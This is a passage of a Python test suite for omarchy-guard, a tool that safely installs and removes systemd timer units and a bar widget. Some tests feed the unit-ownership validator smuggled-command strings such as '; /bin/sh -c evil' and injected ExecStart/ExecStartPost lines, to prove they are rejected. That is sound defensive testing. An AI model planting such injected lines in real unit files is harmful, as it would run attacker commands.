        table.update(overrides)
        return table

    def stopped_and_disabled(self, **overrides):
        table = {"is-active": self.state(self.INACTIVE),
                 "is-enabled": self.state(self.DISABLED)}
        table.update(overrides)
        return table

    def verbs(self):
        return [c[2] for c in self.calls]

    def write_units(self):
        (self.unit_dir / "omarchy-guard-check.timer").write_text("[Timer]\n")
        (self.unit_dir / "omarchy-guard-check.service").write_text("[Service]\n")

    def units_present(self):
        return ((self.unit_dir / "omarchy-guard-check.timer").exists(),
                (self.unit_dir / "omarchy-guard-check.service").exists())

    def run_uninstall(self):
        out = io.StringIO()
        real, sys.stdout = sys.stdout, out
        try:
            return og.cmd_uninstall_timer(types.SimpleNamespace()), out.getvalue()
        finally:
            sys.stdout = real

    def run_expecting_failure(self):
        out = io.StringIO()
        real, sys.stdout = sys.stdout, out
        try:
            og.cmd_uninstall_timer(types.SimpleNamespace())
        except og.GuardError as exc:
            return exc, out.getvalue()
        finally:
            sys.stdout = real
        self.fail("expected GuardError")

    # ---- normal paths -------------------------------------------------------

    def test_active_and_enabled_is_stopped_disabled_and_deleted(self):
        self.write_units()
        self.stub_systemctl(self.running_and_enabled(),
                            query_results=self.stopped_and_disabled())
        rc, out = self.run_uninstall()
        self.assertEqual(rc, 0)
        self.assertIn("stop", self.verbs())
        self.assertIn("disable", self.verbs())
        self.assertEqual(self.units_present(), (False, False))
        self.assertEqual(self.verbs()[-1], "daemon-reload")
        self.assertIn("confirmed the timer is inactive and disabled", out)

    def test_disabled_but_active_timer_is_still_stopped(self):
        """`disable` alone would leave it firing; it must be stopped explicitly."""
        self.write_units()
        self.stub_systemctl(
            {"is-active": self.state(self.ACTIVE), "is-enabled": self.state(self.DISABLED)},
            query_results=self.stopped_and_disabled())
        rc, out = self.run_uninstall()
        self.assertEqual(rc, 0)
        self.assertIn("stop", self.verbs())
        self.assertNotIn("disable", self.verbs(), "nothing to disable")
        self.assertIn("stopped omarchy-guard-check.timer", out)
        self.assertIn("was not enabled", out)

    def test_disabled_but_active_with_missing_unit_files_is_still_stopped(self):
        """State is asked of systemd, never inferred from files on disk."""
        self.assertEqual(self.units_present(), (False, False))
        self.stub_systemctl(
            {"is-active": self.state(self.ACTIVE), "is-enabled": self.state(self.NO_UNIT_FILE)},
            query_results={"is-active": self.state(self.INACTIVE),
                           "is-enabled": self.state(self.NO_UNIT_FILE)})
        rc, out = self.run_uninstall()
        self.assertEqual(rc, 0)
        self.assertIn("stop", self.verbs())
        self.assertIn("already absent", out)

    def test_enabled_but_inactive_is_disabled_without_a_stop(self):
        self.write_units()
        self.stub_systemctl(
            {"is-active": self.state(self.INACTIVE), "is-enabled": self.state(self.ENABLED)},
            query_results=self.stopped_and_disabled())
        rc, out = self.run_uninstall()
        self.assertEqual(rc, 0)
        self.assertNotIn("stop", self.verbs())
        self.assertIn("disable", self.verbs())
        self.assertIn("was not running", out)

    def test_truly_absent_is_idempotent(self):
        """No unit file at all: `is-enabled` says so on stderr, not by exit code."""
        self.stub_systemctl({"is-active": self.state(self.INACTIVE),
                             "is-enabled": self.state(self.NO_UNIT_FILE)})
        rc, out = self.run_uninstall()
        self.assertEqual(rc, 0)
        self.assertIn("was not running", out)
        self.assertIn("was not enabled", out)
        self.assertIn("already absent", out)
        self.assertNotIn("stop", self.verbs())
        self.assertNotIn("disable", self.verbs())

    def test_the_not_found_word_is_read_as_not_enabled(self):
        """The shape systemd actually prints here: "not-found" with exit 4."""
        self.stub_systemctl({"is-active": (4, "inactive\n", ""),
                             "is-enabled": (4, "not-found\n", "")})
        rc, out = self.run_uninstall()
        self.assertEqual(rc, 0)
        self.assertIn("was not enabled", out)
        self.assertNotIn("disable", self.verbs())

    def test_a_failed_timer_counts_as_not_running(self):
        self.write_units()
        self.stub_systemctl({"is-active": self.state(self.FAILED),
                             "is-enabled": self.state(self.DISABLED)})
        rc, out = self.run_uninstall()
        self.assertEqual(rc, 0)
        self.assertNotIn("stop", self.verbs())
        self.assertEqual(self.units_present(), (False, False))

    def test_static_is_not_treated_as_enabled(self):
        """`disable` cannot undo `static`, so asking it to would be noise."""
        self.write_units()
        self.stub_systemctl({"is-active": self.state(self.INACTIVE),
                             "is-enabled": self.state(self.STATIC)})
        rc, out = self.run_uninstall()
        self.assertEqual(rc, 0)
        self.assertNotIn("disable", self.verbs())
        self.assertIn("was not enabled", out)

    def test_successful_removal_deletes_exactly_two_files(self):
        self.write_units()
        sentinels = ["other.timer", "other.service", "omarchy-guard-check.timer.bak"]
        for name in sentinels:
            (self.unit_dir / name).write_text("keep me")
        self.stub_systemctl(self.running_and_enabled(),
                            query_results=self.stopped_and_disabled())
        self.run_uninstall()
        self.assertEqual(sorted(q.name for q in self.unit_dir.iterdir()), sorted(sentinels))

    # ---- uncertainty is not "nothing to do" ---------------------------------

    def assert_uncertain(self, overrides, needle="could not determine"):
        """One verb is unanswerable; every other one gives a definite answer.

        Isolating it matters: if both queries were left ambiguous, a version
        that read only the exit code would still raise — because of the *other*
        query — and the test would pass while proving nothing about this one.
        """
        self.write_units()
        self.stub_systemctl(self.stopped_and_disabled(**overrides))
        exc, _out = self.run_expecting_failure()
        self.assertIn(needle, str(exc))
        self.assertIn("KEPT", str(exc))
        self.assertEqual(self.units_present(), (True, True),
                         "an unknown state must never cost the unit files")
        for destructive in ("stop", "disable", "daemon-reload"):
            self.assertNotIn(destructive, self.verbs(),
                             f"{destructive} ran despite an unknown state")

    def test_is_active_bus_error_is_not_read_as_inactive(self):
        self.assert_uncertain({"is-active": self.state(self.BUS_ERROR)})

    def test_is_enabled_bus_error_is_not_read_as_disabled(self):
        self.write_units()
        self.stub_systemctl({"is-active": self.state(self.INACTIVE),
                             "is-enabled": self.state(self.BUS_ERROR)})
        exc, _out = self.run_expecting_failure()
        self.assertIn("could not determine", str(exc))
        self.assertIn("KEPT", str(exc))
        self.assertEqual(self.units_present(), (True, True))
        self.assertNotIn("disable", self.verbs())

    def test_malformed_state_word_is_uncertainty(self):
        self.assert_uncertain({"is-active": (1, "not a state at all\n", "")})

    def test_several_state_words_are_uncertainty(self):
        self.assert_uncertain({"is-active": (0, "active\ninactive\n", "")})

    def test_unknown_future_state_word_is_uncertainty(self):
        self.assert_uncertain({"is-active": (1, "hibernating\n", "")})

    def test_active_word_with_a_failure_exit_is_uncertainty(self):
        self.assert_uncertain({"is-active": (1, "active\n", "")})

    def test_permission_error_is_uncertainty(self):
        self.assert_uncertain(
            {"is-active": (1, "", "Interactive authentication required.\n")})

    def test_a_timeout_is_uncertainty(self):
        self.write_units()

        def timing_out(argv, **kwargs):
            self.calls.append(list(argv))
            raise subprocess.TimeoutExpired(argv, 30)

        og.subprocess.run = timing_out
        self.addCleanup(lambda: setattr(og.subprocess, "run", _deny_subprocess))
        exc, _out = self.run_expecting_failure()
        self.assertIn("timed out", str(exc))
        self.assertIn("KEPT", str(exc))
        self.assertEqual(self.units_present(), (True, True))

    def test_a_missing_systemctl_is_uncertainty(self):
        self.write_units()

        def absent(argv, **kwargs):
            self.calls.append(list(argv))
            raise FileNotFoundError(errno.ENOENT, "No such file or directory", "systemctl")

        og.subprocess.run = absent
        self.addCleanup(lambda: setattr(og.subprocess, "run", _deny_subprocess))
        exc, _out = self.run_expecting_failure()
        self.assertIn("systemctl is not installed", str(exc))
        self.assertEqual(self.units_present(), (True, True))

    def test_uncertainty_message_is_sanitized_and_bounded(self):
        self.write_units()
        noisy = f"boom{ESC}[2J" + ("x" * 5000) + "TAIL_MARKER"
        self.stub_systemctl({"is-active": (1, "", noisy)})
        exc, _out = self.run_expecting_failure()
        self.assertNotIn(ESC, str(exc))
        self.assertNotIn("TAIL_MARKER", str(exc))

    # ---- the post-condition must be verified, not assumed --------------------

    def test_a_timer_still_running_after_a_successful_stop_keeps_the_units(self):
        """`systemctl stop` can exit 0 while the unit is still up."""
        self.write_units()
        self.stub_systemctl(self.running_and_enabled(),
                            query_results={"is-active": self.state(self.ACTIVE),
                                           "is-enabled": self.state(self.DISABLED)})
        exc, _out = self.run_expecting_failure()
        self.assertIn("still running", str(exc))
        self.assertIn("KEPT", str(exc))
        self.assertEqual(self.units_present(), (True, True))
        self.assertNotIn("daemon-reload", self.verbs())

    def test_a_timer_still_enabled_after_a_successful_disable_keeps_the_units(self):
        self.write_units()
        self.stub_systemctl(self.running_and_enabled(),
                            query_results={"is-active": self.state(self.INACTIVE),
                                           "is-enabled": self.state(self.ENABLED)})
        exc, _out = self.run_expecting_failure()
        self.assertIn("still enabled", str(exc))
        self.assertEqual(self.units_present(), (True, True))

    def test_verification_that_cannot_be_answered_keeps_the_units(self):
        self.write_units()
        self.stub_systemctl(self.running_and_enabled(),
                            query_results={"is-active": self.state(self.BUS_ERROR),
                                           "is-enabled": self.state(self.DISABLED)})
        exc, _out = self.run_expecting_failure()
        self.assertIn("could not be confirmed", str(exc))
        self.assertEqual(self.units_present(), (True, True))

    def test_state_is_re_queried_after_stop_and_disable(self):
        self.write_units()
        self.stub_systemctl(self.running_and_enabled(),
                            query_results=self.stopped_and_disabled())
        self.run_uninstall()
        self.assertEqual(self.verbs().count("is-active"), 2)
        self.assertEqual(self.verbs().count("is-enabled"), 2)
        # ...and both re-queries happen after the destructive verbs.
        self.assertGreater(len(self.verbs()) - 1 - self.verbs()[::-1].index("is-active"),
                           self.verbs().index("disable"))

    # ---- failure must preserve the units ------------------------------------

    def test_stop_failure_preserves_both_unit_files(self):
        self.write_units()
        self.stub_systemctl(self.running_and_enabled(stop=(1, "", "job failed")))
        exc, _out = self.run_expecting_failure()
        self.assertIn("KEPT", str(exc))
        self.assertEqual(self.units_present(), (True, True),
                         "units must survive so the timer stays recoverable")
        self.assertNotIn("daemon-reload", self.verbs(),
                         "no destructive cleanup after a failed stop")

    def test_disable_failure_preserves_both_unit_files(self):
        self.write_units()
        self.stub_systemctl(self.running_and_enabled(disable=(1, "", "unit is masked")))
        exc, _out = self.run_expecting_failure()
        self.assertIn("KEPT", str(exc))
        self.assertEqual(self.units_present(), (True, True))

    def test_failure_message_is_sanitized_and_bounded(self):
        self.write_units()
        noisy = f"boom{ESC}[2J" + ("x" * 5000) + "TAIL_MARKER"
        self.stub_systemctl(self.running_and_enabled(stop=(1, "", noisy)))
        exc, _out = self.run_expecting_failure()
        self.assertNotIn(ESC, str(exc))
        self.assertNotIn("TAIL_MARKER", str(exc))

    def test_daemon_reload_failure_is_reported(self):
        self.write_units()
        self.stub_systemctl(self.stopped_and_disabled(
            **{"daemon-reload": (1, "", "bus error")}))
        exc, _out = self.run_expecting_failure()
        self.assertIn("daemon-reload", str(exc))

    # ---- fail-closed deletion ----------------------------------------------

    def test_refuses_to_delete_through_a_symlinked_unit(self):
        outside = self.tmp / "precious.service"
        outside.write_text("do not delete me")
        (self.unit_dir / "omarchy-guard-check.timer").write_text("[Timer]\n")
        (self.unit_dir / "omarchy-guard-check.service").symlink_to(outside)
        self.stub_systemctl(self.stopped_and_disabled())
        exc, _out = self.run_expecting_failure()
        self.assertIn("symlink", str(exc))
        self.assertTrue(outside.is_file())
        self.assertEqual(outside.read_text(), "do not delete me")

    def test_refuses_a_non_regular_unit_path(self):
        (self.unit_dir / "omarchy-guard-check.timer").mkdir()
        self.stub_systemctl(self.stopped_and_disabled())
        exc, _out = self.run_expecting_failure()
        self.assertIn("not a regular file", str(exc))

    def test_refuses_a_symlinked_unit_directory(self):
        elsewhere = self.tmp / "elsewhere"
        elsewhere.mkdir()
        (elsewhere / "omarchy-guard-check.timer").write_text("someone else's")
        shutil.rmtree(self.unit_dir)
        self.unit_dir.symlink_to(elsewhere)
        self.stub_systemctl(self.stopped_and_disabled())
        exc, _out = self.run_expecting_failure()
        self.assertIn("KEPT", str(exc))
        self.assertEqual((elsewhere / "omarchy-guard-check.timer").read_text(),
                         "someone else's")

    def test_registry_and_reports_are_preserved(self):
        self.write_units()
        og.REGISTRY_PATH.parent.mkdir(parents=True, exist_ok=True)
        og.save_registry({"version": og.REGISTRY_VERSION, "plugins": {}})
        og.REPORTS_DIR.mkdir(parents=True, exist_ok=True)
        (og.REPORTS_DIR / "demo.md").write_text("an audit report")
        plugin = og.PLUGINS_DIR / "someone.else"
        plugin.mkdir(parents=True, exist_ok=True)
        (plugin / "manifest.json").write_text("{}")
        self.stub_systemctl(self.running_and_enabled(),
                            query_results=self.stopped_and_disabled())
        self.run_uninstall()
        self.assertTrue(og.REGISTRY_PATH.is_file())
        self.assertEqual((og.REPORTS_DIR / "demo.md").read_text(), "an audit report")
        self.assertTrue((plugin / "manifest.json").is_file())


class TestManualWidgetInstall(MarketplaceTestCase):
    """A plain, non-git, CLI-free copy that never overwrites."""

    def setUp(self):
        super().setUp()
        self.plugins = self.home / ".config/omarchy/plugins"
        self.target = self.plugins / "io.github.vltic.guard"
        self.enable_calls = []

        def fake_run(argv, **kwargs):
            self.enable_calls.append(list(argv))
            return subprocess_result(argv, 0, "")

        og.subprocess.run = fake_run
        self.addCleanup(lambda: setattr(og.subprocess, "run", _deny_subprocess))

    def test_installs_a_plain_copy(self):
        ok, msg = og.install_bar_widget()
        self.assertTrue(ok, msg)
        self.assertTrue((self.target / "manifest.json").is_file())
        self.assertTrue((self.target / "widget/BarWidget.qml").is_file())
        self.assertTrue((self.target / "widget/Panel.qml").is_file())

    def test_never_copies_the_cli_or_git(self):
        og.install_bar_widget()
        self.assertFalse((self.target / "omarchy-guard").exists())
        self.assertFalse((self.target / ".git").exists())
        self.assertFalse((self.target / "tests").exists())

    def test_copy_contains_no_symlinks(self):
        og.install_bar_widget()
        self.assertEqual([str(q) for q in self.target.rglob("*") if q.is_symlink()], [])

    def test_repeated_install_is_idempotent(self):
        ok1, _ = og.install_bar_widget()
        before = (self.target / "widget/Panel.qml").read_bytes()
        ok2, msg = og.install_bar_widget()
        self.assertTrue(ok1 and ok2, msg)
        self.assertEqual((self.target / "widget/Panel.qml").read_bytes(), before)

    def test_user_modifications_are_never_overwritten(self):
        og.install_bar_widget()
        edited = self.target / "widget/Panel.qml"
        edited.write_text("// my local experiment\n")
        ok, msg = og.install_bar_widget()
        self.assertFalse(ok)
        self.assertIn("different contents", msg)
        self.assertEqual(edited.read_text(), "// my local experiment\n")

    def test_unexpected_extra_files_block_reinstall(self):
        og.install_bar_widget()
        (self.target / "surprise.qml").write_text("//\n")
        ok, msg = og.install_bar_widget()
        self.assertFalse(ok)
        self.assertIn("unexpected files", msg)

    def test_the_fixture_matches_the_real_payload(self):
        """If these drift apart, every test built on the fixture is testing a
        layout the guard never produces."""
        root = self.tmp / "fixture"
        self.fake_install(root, with_cli=False)
        for rel in og.WIDGET_COPY_FILES:
            self.assertEqual((root / rel).read_bytes(),
                             (REPO_ROOT / rel).read_bytes(), rel)

    def test_our_own_marketplace_checkout_is_left_intact_and_enabled(self):
        """Auto-enable only when this running guard IS that checkout."""
        self.fake_install(self.target, with_cli=True, git=True)
        marker = self.target / "omarchy-guard"
        og._guard_root = lambda: self.target.resolve()
        self.addCleanup(lambda: setattr(og, "_guard_root", _real_guard_root))
        ok, msg = og.install_bar_widget()
        self.assertTrue(ok, msg)
        self.assertIn("this marketplace checkout", msg)
        self.assertTrue((self.target / ".git").is_dir(), "must not be replaced")
        self.assertTrue(marker.is_file(), "bundled CLI must survive")
        self.assertTrue(any("enable" in " ".join(c) for c in self.enable_calls))

    def test_a_foreign_git_checkout_is_never_auto_enabled(self):
        """A .git directory is not proof of provenance. Someone else's clone
        sitting at this id must be left alone, not handed to the shell."""
        self.fake_install(self.target, with_cli=True, git=True)
        (self.target / "widget/Panel.qml").write_text("// not our code\n")
        sentinel = (self.target / "widget/Panel.qml").read_text()

        ok, msg = og.install_bar_widget()

        self.assertFalse(ok)
        self.assertIn("not this installation", msg)
        self.assertEqual(self.enable_calls, [], "must not enable a foreign checkout")
        self.assertTrue((self.target / ".git").is_dir(), "must be left untouched")
        self.assertEqual((self.target / "widget/Panel.qml").read_text(), sentinel)

    def test_a_dangling_target_symlink_with_git_is_not_treated_as_ours(self):
        self.plugins.mkdir(parents=True)
        self.target.symlink_to(self.tmp / "nowhere")
        ok, msg = og.install_bar_widget()
        self.assertFalse(ok)
        self.assertEqual(self.enable_calls, [])

    def test_refuses_a_symlinked_plugin_directory(self):
        elsewhere = self.tmp / "elsewhere"
        elsewhere.mkdir()
        self.plugins.mkdir(parents=True)
        self.target.symlink_to(elsewhere)
        ok, msg = og.install_bar_widget()
        self.assertFalse(ok)
        self.assertIn("symlink", msg)

    def test_refuses_a_non_directory_at_the_target(self):
        self.plugins.mkdir(parents=True)
        self.target.write_text("not a plugin")
        ok, msg = og.install_bar_widget()
        self.assertFalse(ok)
        self.assertIn("not a directory", msg)

    def test_no_staging_directory_is_left_behind(self):
        og.install_bar_widget()
        leftovers = [q.name for q in self.plugins.iterdir() if "guardstage" in q.name]
        self.assertEqual(leftovers, [])


class TestTimerAcrossLayouts(GuardTestCase):
    """install-timer resolves its own path, so it works from either layout."""

    def test_exec_start_resolves_from_the_running_file(self):
        src = (REPO_ROOT / "omarchy-guard").read_text()
        body = src[src.index("def cmd_install_timer"):]
        self.assertIn("Path(__file__).resolve()", body[:400])

    def test_marketplace_path_is_accepted_and_quoted(self):
        exe = "/home/user/.config/omarchy/plugins/io.github.example.guard/omarchy-guard"
        og.require_unit_exec_path(exe)
        unit = og.SERVICE_UNIT.format(exe=exe)
        self.assertIn(f'ExecStart="{exe}" check --notify', unit)

    def test_manual_repo_path_with_spaces_is_accepted_and_quoted(self):
        exe = "/home/user/My Projects/omarchy-guard/omarchy-guard"
        og.require_unit_exec_path(exe)
        unit = og.SERVICE_UNIT.format(exe=exe)
        self.assertIn(f'ExecStart="{exe}" check --notify', unit)


class TestUnitFileInstallation(MarketplaceTestCase):
    """install-timer writes unit files; it must never write through one.

    `Path.write_text` opens O_CREAT|O_TRUNC and follows whatever is at the name.
    A symlink at ~/.config/systemd/user/omarchy-guard-check.service pointing at
    any file the user can write would have been truncated and replaced with a
    systemd unit — by a command whose sibling, uninstall-timer, already refused
    to *delete* through exactly that symlink.
    """

    def setUp(self):
        super().setUp()
        self.unit_dir = self.home / ".config/systemd/user"
        self.unit_dir.mkdir(parents=True)
        self.service = self.unit_dir / "omarchy-guard-check.service"
        self.timer = self.unit_dir / "omarchy-guard-check.timer"
        self.calls = []
        self._real_widget = og.install_bar_widget
        og.install_bar_widget = lambda: (True, "widget installed")
        self.addCleanup(lambda: setattr(og, "install_bar_widget", self._real_widget))

        def fake_run(argv, **kwargs):
            self.calls.append(list(argv))
            self.assertEqual(argv[0], "systemctl")
            return subprocess_result(argv, 0, "")

        og.subprocess.run = fake_run
        self.addCleanup(lambda: setattr(og.subprocess, "run", _deny_subprocess))

    def run_install(self):
        out = io.StringIO()
        real_out, sys.stdout = sys.stdout, out
        try:
            return og.cmd_install_timer(types.SimpleNamespace()), out.getvalue()
        finally:
            sys.stdout = real_out

    def run_expecting_failure(self):
        out = io.StringIO()
        real_out, sys.stdout = sys.stdout, out
        try:
            og.cmd_install_timer(types.SimpleNamespace())
        except og.GuardError as exc:
            return exc, out.getvalue()
        finally:
            sys.stdout = real_out
        self.fail("expected GuardError")

    def leftovers(self):
        return sorted(q.name for q in self.unit_dir.iterdir()
                      if "guardtmp" in q.name)

    def exe(self):
        return str(Path(og.__file__).resolve())

    # ---- the happy paths ----------------------------------------------------

    def test_fresh_install_writes_both_marked_units(self):
        rc, _out = self.run_install()
        self.assertEqual(rc, 0)
        for path in (self.service, self.timer):
            self.assertTrue(path.is_file(), path)
            self.assertTrue(path.read_text().startswith(og.GUARD_UNIT_MARKER),
                            f"{path.name} carries no ownership marker")
        self.assertIn(f'ExecStart="{self.exe()}" check --notify',
                      self.service.read_text())
        self.assertEqual(self.leftovers(), [])

    def test_reinstall_over_its_own_units_is_idempotent(self):
        self.run_install()
        before = (self.service.read_bytes(), self.timer.read_bytes())
        inodes = (self.service.stat().st_ino, self.timer.stat().st_ino)
        rc, _out = self.run_install()
        self.assertEqual(rc, 0)
        self.assertEqual((self.service.read_bytes(), self.timer.read_bytes()), before)
        self.assertEqual((self.service.stat().st_ino, self.timer.stat().st_ino), inodes,
                         "an unchanged unit must not be rewritten at all")
        self.assertEqual(self.leftovers(), [])

    def test_the_previous_unmarked_format_is_recognised_and_upgraded(self):
        """Existing users have units with no marker; they must still upgrade."""
        self.service.write_text(og.PREVIOUS_SERVICE_UNIT.format(
            exe="/somewhere/else/omarchy-guard"))
        self.timer.write_text(og.PREVIOUS_TIMER_UNIT)

        rc, _out = self.run_install()

        self.assertEqual(rc, 0)
        self.assertTrue(self.service.read_text().startswith(og.GUARD_UNIT_MARKER))
        self.assertTrue(self.timer.read_text().startswith(og.GUARD_UNIT_MARKER))
        self.assertIn(f'ExecStart="{self.exe()}" check --notify',
                      self.service.read_text())
        self.assertEqual(self.leftovers(), [])

    # Paths install-timer could really have written, in either legacy form.
    PLAUSIBLE_EXES = (
        "/home/u/Projects/omarchy-guard/omarchy-guard",
        "/home/u/.config/omarchy/plugins/io.github.vltic.guard/omarchy-guard",
        "/opt/omarchy-guard",
    )

    def test_the_previous_format_is_matched_for_any_exec_path(self):
        for template in og.RECOGNISED_SERVICE_UNITS:
            for exe in self.PLAUSIBLE_EXES:
                with self.subTest(exe=exe, template=template.splitlines()[-1]):
                    self.assertTrue(og._unit_is_guard_owned(
                        template.format(exe=exe), og.RECOGNISED_SERVICE_UNITS))

    def test_a_quoted_legacy_path_may_contain_spaces(self):
        """require_unit_exec_path allows them and the quotes bound them, so
        refusing them would strand the installs this recognition is for."""
        spaced = "/home/user/My Projects/omarchy-guard/omarchy-guard"
        self.assertEqual(og.require_unit_exec_path(spaced), spaced)
        self.assertTrue(og._unit_is_guard_owned(
            og.PREVIOUS_SERVICE_UNIT.format(exe=spaced), og.RECOGNISED_SERVICE_UNITS))

    def test_the_unquoted_legacy_path_is_bounded_by_the_rest_of_the_line(self):
        """Nothing quotes it, so the ExecStart value has to be checked itself.

        Without that, `[^\n]*` accepts an appended argument or a smuggled
        command as "the path" and the unit gets replaced — or, worse, is treated
        as guard-written when the guard never wrote it.
        """
        for exe in ("/home/a b/omarchy-guard",            # a space starts an arg
                    "/x/omarchy-guard --evil",
                    "/x/omarchy-guard; /bin/sh -c evil",
                    "/x/omarchy-guard\targ"):
            with self.subTest(exe=exe):
                self.assertFalse(og._unit_is_guard_owned(
                    og.PREVIOUS_SERVICE_UNIT_UNQUOTED.format(exe=exe),
                    og.RECOGNISED_SERVICE_UNITS))

    def test_a_legacy_path_must_be_absolute_and_named_omarchy_guard(self):
        for template in og.RECOGNISED_SERVICE_UNITS:
            for exe in ("omarchy-guard",                   # relative
                        "../omarchy-guard",
                        "/usr/bin/curl",                   # wrong program
                        "/x/omarchy-guard-evil",
                        "/x/%h/omarchy-guard",             # systemd specifier
                        "/x/$EVIL/omarchy-guard",          # variable expansion
                        "/x/\\omarchy-guard"):             # escape
                with self.subTest(exe=exe, template=template.splitlines()[-1]):
                    self.assertFalse(og._unit_is_guard_owned(
                        template.format(exe=exe), og.RECOGNISED_SERVICE_UNITS))

    def test_the_unquoted_exec_start_format_is_still_recognised(self):
        """An older release wrote ExecStart without quotes.

        Found on a real installation while this change was being tested. If only
        the newest predecessor were recognised, install-timer would refuse to
        touch a unit the guard itself had written, telling the user their own
        file was somebody else's.
        """
        legacy = og.PREVIOUS_SERVICE_UNIT_UNQUOTED.format(
            exe="/home/user/Projects/omarchy-guard/omarchy-guard")
        self.assertNotIn('ExecStart="', legacy)
        self.assertTrue(og._unit_is_guard_owned(legacy, og.RECOGNISED_SERVICE_UNITS))
        # ...and it is genuinely a different format, not the same one twice.
        self.assertNotEqual(og.PREVIOUS_SERVICE_UNIT, og.PREVIOUS_SERVICE_UNIT_UNQUOTED)

    def test_every_recognised_format_upgrades_in_place(self):
        for template in og.RECOGNISED_SERVICE_UNITS:
            with self.subTest(template=template.splitlines()[-1]):
                self.service.write_text(
                    template.format(exe="/somewhere/else/omarchy-guard"))
                self.timer.write_text(og.PREVIOUS_TIMER_UNIT)
                rc, _out = self.run_install()
                self.assertEqual(rc, 0)
                self.assertTrue(self.service.read_text().startswith(og.GUARD_UNIT_MARKER))
                self.assertIn(f'ExecStart="{self.exe()}" check --notify',
                              self.service.read_text())
                self.assertEqual(self.leftovers(), [])

    def test_a_tampered_previous_unit_is_not_recognised(self):
        """Only the ExecStart *path* may vary; the rest is matched exactly."""
        for template in og.RECOGNISED_SERVICE_UNITS:
            with self.subTest(template=template.splitlines()[-1]):
                tampered = template.format(exe="/x/omarchy-guard").replace(
                    "check --notify", "check --notify\nExecStartPost=/bin/sh -c evil")
                self.assertFalse(
                    og._unit_is_guard_owned(tampered, og.RECOGNISED_SERVICE_UNITS))

    def test_an_injected_exec_line_cannot_pass_as_a_path(self):
        for template in og.RECOGNISED_SERVICE_UNITS:
            for payload in ('x" \nExecStart=/bin/sh -c evil\n#',
                            'x\nExecStartPost=/bin/sh -c evil'):
                with self.subTest(template=template.splitlines()[-1]):
                    smuggled = template.replace("{exe}", payload)
                    self.assertFalse(
                        og._unit_is_guard_owned(smuggled, og.RECOGNISED_SERVICE_UNITS))

    def test_a_timer_unit_is_never_matched_against_a_service_template(self):
        self.assertFalse(og._unit_is_guard_owned(
            og.PREVIOUS_TIMER_UNIT, og.RECOGNISED_SERVICE_UNITS))
        self.assertFalse(og._unit_is_guard_owned(
            og.PREVIOUS_SERVICE_UNIT.format(exe="/x"), og.RECOGNISED_TIMER_UNITS))

    # ---- everything that is not ours survives untouched ---------------------

    def assert_units_never_written(self, exc):
        self.assertEqual(self.leftovers(), [], "a temporary unit file was left behind")
        self.assertNotIn("systemctl", [c[0] for c in self.calls],
                         "systemctl ran despite the unit not being installable")

    def test_a_symlinked_service_path_is_refused_and_its_target_survives(self):
        outside = self.tmp / "precious"
        outside.write_text("do not truncate me")
        self.service.symlink_to(outside)

        exc, _out = self.run_expecting_failure()

        self.assertIn("symlink", str(exc))
        self.assertEqual(outside.read_text(), "do not truncate me")
        self.assertTrue(self.service.is_symlink(), "the link itself must survive")
        self.assertFalse(self.timer.exists(), "nothing may be installed either")
        self.assert_units_never_written(exc)

    def test_a_symlinked_timer_path_is_refused_and_its_target_survives(self):
        outside = self.tmp / "bashrc"
        outside.write_text("# the user's shell rc")
        self.timer.symlink_to(outside)

        exc, _out = self.run_expecting_failure()

        self.assertIn("symlink", str(exc))
        self.assertEqual(outside.read_text(), "# the user's shell rc")
        self.assertTrue(self.timer.is_symlink())

    def test_an_unrelated_regular_file_is_refused_unchanged(self):
        self.service.write_text("[Service]\nExecStart=/usr/bin/something-else\n")
        before = self.service.read_bytes()

        exc, _out = self.run_expecting_failure()

        self.assertIn("not written by omarchy-guard", str(exc))
        self.assertEqual(self.service.read_bytes(), before)
        self.assert_units_never_written(exc)

    def test_a_directory_at_a_unit_path_is_refused(self):
        self.service.mkdir()
        (self.service / "keep").write_text("inside")

        exc, _out = self.run_expecting_failure()

        self.assertIn("not a regular file", str(exc))
        self.assertEqual((self.service / "keep").read_text(), "inside")

    def test_a_special_node_at_a_unit_path_is_refused(self):
        os.mkfifo(self.service)
        self.addCleanup(lambda: self.service.unlink(missing_ok=True))

        exc, _out = self.run_expecting_failure()

        self.assertIn("not a regular file", str(exc))
        self.assertTrue(stat.S_ISFIFO(os.lstat(self.service).st_mode),
                        "the FIFO must survive; opening it would have blocked")

    def test_reading_a_fifo_cannot_block(self):
        """The lstat above is what normally refuses it, but the read itself has
        to be safe too: open(2) on a FIFO for reading blocks until a writer
        appears, which would hang install-timer rather than fail it. O_NONBLOCK
        plus an fstat of the descriptor actually opened decides instead."""
        fifo = self.unit_dir / "a-fifo"
        os.mkfifo(fifo)
        self.addCleanup(lambda: fifo.unlink(missing_ok=True))
        fd = os.open(self.unit_dir, os.O_RDONLY | os.O_DIRECTORY)
        try:
            with self.assertRaises(OSError) as caught:
                og._read_file_at(fd, "a-fifo")     # must return, not block
            self.assertIn("not a regular file", str(caught.exception))
        finally:
            os.close(fd)

    def test_reading_a_regular_file_still_works(self):
        (self.unit_dir / "plain").write_bytes(b"contents\n")
        fd = os.open(self.unit_dir, os.O_RDONLY | os.O_DIRECTORY)
        try:
            self.assertEqual(og._read_file_at(fd, "plain"), b"contents\n")
        finally:
            os.close(fd)

    def test_a_symlinked_unit_directory_is_refused(self):
        elsewhere = self.tmp / "elsewhere"
        elsewhere.mkdir()
        (elsewhere / "keep").write_text("not ours")
        shutil.rmtree(self.unit_dir)
        self.unit_dir.symlink_to(elsewhere)

        exc, _out = self.run_expecting_failure()

        self.assertIn("symlink", str(exc))
        self.assertEqual(sorted(q.name for q in elsewhere.iterdir()), ["keep"])

    def test_a_binary_unit_file_is_refused_rather_than_crashing(self):
        self.service.write_bytes(b"\xff\xfe not utf-8 at all")
        exc, _out = self.run_expecting_failure()
        self.assertIn("not written by omarchy-guard", str(exc))
        self.assertEqual(self.service.read_bytes(), b"\xff\xfe not utf-8 at all")

    # ---- how the bytes actually land ---------------------------------------

    def test_replacement_never_writes_into_the_existing_inode(self):
        """Landed by rename, so a hardlink at the unit's name reaches nothing."""
        self.service.write_text(og.PREVIOUS_SERVICE_UNIT.format(exe="/old/omarchy-guard"))
        self.timer.write_text(og.PREVIOUS_TIMER_UNIT)
        hardlink = self.tmp / "hardlink-to-the-old-unit"
        os.link(self.service, hardlink)
        old_inode = self.service.stat().st_ino

        rc, _out = self.run_install()

        self.assertEqual(rc, 0)
        self.assertEqual(hardlink.read_text(),
                         og.PREVIOUS_SERVICE_UNIT.format(exe="/old/omarchy-guard"),
                         "the old inode was written into rather than replaced")
        self.assertNotEqual(self.service.stat().st_ino, old_inode)

    def test_no_temporary_file_survives_a_write_failure(self):
        real_write = og.os.write
